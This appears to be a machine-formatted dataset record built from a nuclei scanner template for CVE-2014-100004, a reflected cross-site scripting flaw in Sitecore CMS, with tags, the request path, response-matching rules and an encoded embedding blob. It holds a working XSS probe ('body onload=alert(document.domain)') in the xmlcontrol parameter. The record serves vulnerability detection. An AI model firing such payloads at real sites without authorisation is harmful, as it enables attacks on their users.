# Slot: a73bfdd03ddf8fed
## Domain
security/nuclei/medium

## Invariant
Sitecore CMS - Cross-Site Scripting

## Context
tags: cve, cve2014, xss, sitecore, cms, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2014/CVE-2014-100004.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?xmlcontrol=body%20onload=alert(document.domain)']

## Gate
- word part=body values=['<body onload=alert(document.domain) />'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5ez2+hIC8gTv/hf6BxYGCvgfEAQKCQvj9gsE4PTMBuwE/wwBCgoNEh8D8wTz6QsF/wQb9AAI7wILCv4DAAHHFwUR+e7sAPkIBB0LEQfy+fjr+QD2BAsFGBwB+tkq+dcAIfv6ffcJ9/0Z/u/pCwcFDg/gA+H8/w0JA/oR8gUPBBT9CgUCAwT8DQcDEvICDwH3BhjxDfnz+R3wAuISAvIH/wnzAEAPx/wX/wPz9gDn+vX7CwwSCQflI/78/PQO/fXp8wwQFf/7CfkwFPIE3woA8fsM7QcW7en4/CIXEdsQ9IH0+/7w8Qf6+AcjDfDR7QgY1/z2Ce3x6gUCKwUL8wgEGOIJBAYIAgfy+/roAwL99h37/QLyEQX/7QT+Cgz77PMOBhHuH/b5GfT5BAvj+/kOBhL//AEM6gAI+fft4/YbCKUADAwA7A7h3RgRC/AG/iEV/QX9/wQ8FfgF8QoZE/T4ExX/AgX7EgHu+fH6/OcL9RLp/gDt+BANCez2+w8BDQrm

## Metadata
- source: marked
- severity: medium
